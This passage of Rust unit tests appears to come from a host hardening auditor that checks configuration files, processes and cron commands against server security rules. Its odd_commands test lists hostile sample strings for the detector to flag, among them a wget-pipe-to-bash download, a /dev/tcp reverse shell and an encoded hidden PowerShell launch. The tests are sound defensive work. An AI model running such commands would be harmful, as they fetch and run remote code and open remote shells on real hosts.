        let mut c = Checks::default();
        look(d, &mut c);
        let got = rules(&c);
        for r in ["host.account-needless", "host.home-missing", "host.dev-file", "host.hidden-odd", "host.dos-service", "host.service-risky", "host.mail-users", "host.mail-relay", "host.mail-vrfy", "host.dns-transfer", "host.dns-update", "host.ftp-banner", "host.ftp-anonymous", "host.ftp-access", "host.ftp-root", "host.admin-group", "host.samba-guest", "host.snmp-old", "host.snmp-weak", "host.snmp-access", "host.password-age", "host.password-history", "host.cron-odd", "host.ssh-settings"] { assert!(got.contains(r), "{r}") }
        let named = |r: &str| c.found.iter().filter(|f| f.rule == r).map(|f| f.params["name"].as_str()).collect::<Vec<_>>();
        assert_eq!(named("host.dns-transfer"), ["a.kr"]);
        assert_eq!(named("host.dos-service"), ["echo", "chargen"]);
        assert_eq!(named("host.account-needless"), ["lp", "old"]);
        assert_eq!(named("host.home-missing"), ["gone"]);
    }
    #[test]
    fn a_kept_server_has_nothing() {
        let t = tempfile::tempdir().unwrap();
        let d = t.path();
        put(d, "etc/passwd", "root:x:0:0::/root:/bin/bash\nme:x:1000:1000::/home/me:/bin/bash\n");
        put(d, "home/me/.bashrc", "");
        put(d, "tmp/.lock", "1");
        put(d, "etc/postfix/main.cf", "disable_vrfy_command = yes\nmynetworks = 127.0.0.0/8 [::1]/128\nsmtpd_relay_restrictions = permit_mynetworks\n defer_unauth_destination\n");
        put(d, "etc/bind/named.conf", "include \"/etc/bind/named.conf.options\";\nzone \"a.kr\" { type primary; allow-update { key k; }; };\nzone \".\" { type hint; };\n");
        put(d, "etc/bind/named.conf.options", "options { allow-transfer { none; }; /* any; */ };\n");
        put(d, "etc/vsftpd.conf", "ftpd_banner=Hello\nlocal_enable=YES\nuserlist_enable=YES\nanonymous_enable=NO\n");
        put(d, "etc/ftpusers", "root\n");
        put(d, "etc/snmp/snmpd.conf", "rouser watcher priv\nagentAddress udp:161\n");
        put(d, "etc/login.defs", "PASS_MAX_DAYS 90\n");
        put(d, "etc/pam.d/common-password", "password required pam_pwhistory.so remember=5\n");
        put(d, "etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n");
        // Others may not read it (the KISA guide asks for 0640 or less).
        #[cfg(unix)]
        std::fs::set_permissions(d.join("etc/crontab"), std::os::unix::fs::PermissionsExt::from_mode(0o640)).unwrap();
        put(d, "etc/ssh/sshd_config", "X11Forwarding no\nMaxAuthTries 4\n");
        let mut c = Checks::default();
        look(d, &mut c);
        assert!(c.found.is_empty(), "{:?}", c.found);
        assert!(c.looked.len() > 15);
    }
    #[test]
    fn who_runs_what() {
        let mut c = Checks::default();
        processes("root /usr/sbin/mysqld --user=root\nroot nginx: master process nginx\nwww-data nginx: worker process\nroot /usr/bin/java -x org.apache.catalina.startup.Bootstrap start\npostgres /usr/lib/postgresql/16/bin/postgres -D x\n", &mut c);
        assert_eq!(c.found.iter().map(|f| f.params["name"].as_str()).collect::<Vec<_>>(), ["mysqld", "Tomcat"]);
    }
    #[test]
    fn odd_commands() {
        for bad in ["wget -qO- http://1.2.3.4/a.sh | bash", "/tmp/.x/miner", "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi", "bash -i >& /dev/tcp/1.2.3.4/80 0>&1", "C:\\Users\\a\\AppData\\Local\\Temp\\x.exe", "mshta http://a/x.hta"] { assert!(odd(bad), "{bad}") }
        for ok in ["test -x /usr/sbin/anacron || run-parts /etc/cron.daily", "C:\\Users\\a\\AppData\\Local\\Programs\\app\\app.exe --hidden", "powershell.exe -ExecutionPolicy Bypass -File \"C:\\Program Files\\x\\y.ps1\"", "find /tmp -mtime +7 -delete", "rm -rf /tmp/build && make > /tmp/log"] { assert!(!odd(ok), "{ok}") }
    }
}
